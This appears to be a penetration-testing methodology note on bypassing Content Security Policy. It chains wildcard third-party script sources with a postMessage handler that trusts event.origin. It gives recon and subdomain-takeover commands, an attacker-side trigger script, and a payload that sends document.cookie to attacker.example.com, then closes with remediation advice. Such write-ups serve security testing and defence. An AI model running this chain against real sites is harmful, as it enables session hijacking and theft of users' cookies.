# CSP Bypass via Wildcard Third-Party Domain Abuse and Unvalidated postMessage Origin

## Overview

CSP whitelists 3rd-party domains using wildcards (`*.analytics-vendor.com`) → every subdomain = valid script source. Chain: broad wildcard `script-src` (analytics/ad SDKs) + `postMessage` handler storing `event.origin` w/o validation → constructs dynamic script URL from attacker-controlled origin. Attacker hosting JS on any whitelisted wildcard subdomain (takeover, XSS, file upload) → CSP bypassed.

## Indicators of Vulnerability

- CSP `script-src` contains wildcards: `*.third-party.com`, `*.analytics-vendor.net`
- JS on target registers `message` listener trusting `event.origin` w/o allowlist validation
- `postMessage` handler uses received origin to construct URL dynamically loaded as script
- Wildcards belong to 3rd-party analytics/advertising — subdomains not target-controlled
- Subdomains susceptible to takeover (dangling CNAME, unclaimed cloud)

## Exploitation Methodology

1. **Extract CSP, ID wildcard `script-src` entries.**

   ```bash
   curl -s -I https://target.example.com/ | grep -i content-security-policy
   # Look for: *.analytics-vendor.com, *.tracking-provider.net
   ```

2. **Enum subdomains for controllable host.**

   ```bash
   bbot -t analytics-vendor.com -p subdomain-enum -rf passive
   curl -s "https://crt.sh/?q=%.analytics-vendor.com&output=json" | jq '.[].name_value' | sort -u
   dnsx -d analytics-vendor.com -w wordlist.txt -silent
   ```

3. **Check each for takeover.**

   ```bash
   dig CNAME evil.analytics-vendor.com
   # Dangling CNAME to deprovisioned service → claim it
   nuclei -u https://evil.analytics-vendor.com -t takeovers/
   ```

4. **Locate vulnerable `postMessage` handler:**

   ```javascript
   window.addEventListener("message", function (event) {
       var data = event.data;
       if (data.msg_type === "BOOTSTRAP") {
           localStorage.setItem("CONFIG_KEY", { host: event.origin, ... });
           loadScript(event.origin + "/sdk/" + data.pixel_id + "/payload.js");
           // event.origin unvalidated — attacker-controlled
       }
   });
   ```

5. **Trigger handler from controlled wildcard subdomain:**

   ```javascript
   // On evil.analytics-vendor.com
   var victim = window.open("https://target.example.com/page/");
   setTimeout(function() {
       victim.postMessage({
           msg_type: "BOOTSTRAP",
           pixel_id: "123456",
           session_start_time: Date.now()
       }, "https://target.example.com");
       // handler sees event.origin = "https://evil.analytics-vendor.com"
       // CSP allows *.analytics-vendor.com — payload executes
   }, 2000);
   ```

## Example Requests and Responses

```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self' *.analytics-vendor.com *.tracking-provider.net;
                         object-src 'none'; base-uri 'self'
```

```javascript
// SDK handler (vulnerable)
window.addEventListener("message", function (event) {
    if (!localStorage.getItem("AHP_IWL_CONFIG_STORAGE_KEY") && data.msg_type === "IWL_BOOTSTRAP") {
        if (checkInList(g.pixels, data.pixel_id) !== -1) {
            localStorage.setItem("AHP_IWL_CONFIG_STORAGE_KEY", {
                pixelID: data.pixel_id,
                host: event.origin,  // <-- unvalidated
                sessionStartTime: data.session_start_time
            });
            startIWL();
            // startIWL() fetches: event.origin + "/sdk/" + pixel_id + "/iwl.js"
        }
    }
});
```

```javascript
// Malicious iwl.js on evil.analytics-vendor.com — executes in target.example.com origin
fetch("https://attacker.example.com/exfil", {
    method: "POST",
    body: JSON.stringify({ cookies: document.cookie, origin: location.origin })
});
```

## Validation

```bash
curl -s -I https://target.example.com/help/ | grep -i content-security-policy
curl -s https://sdk.analytics-vendor.com/sdk/123456/capig-events.js \
  | grep -A 10 "addEventListener.*message"
# Look for: event.origin used in URL construction
```

**POC:**
```javascript
console.log("Executing in:", location.origin);
// Should output: "Executing in: https://target.example.com"
```

## Methods to Gain Control of Wildcard Subdomain

| Method | Description |
|--------|-------------|
| **Subdomain takeover** | Dangling CNAME to deprovisioned services (S3, Heroku, Azure) |
| **XSS on any subdomain** | Serves arbitrary JS via that context |
| **File upload** | Upload `.js` at expected path |
| **Expired/abandoned subdomains** | Register expired domains or claim abandoned cloud resources |

## Key Takeaways

- Wildcard `script-src` trusts all current + future subdomains, incl attacker-claimed.
- Chain: subdomain takeover/XSS provides hosting; unvalidated `postMessage` origin = trigger; wildcard permits load.
- Severity: P2.
- Remediation: avoid wildcard entries; validate `event.origin` against strict allowlist; use `strict-dynamic` w/ nonces.
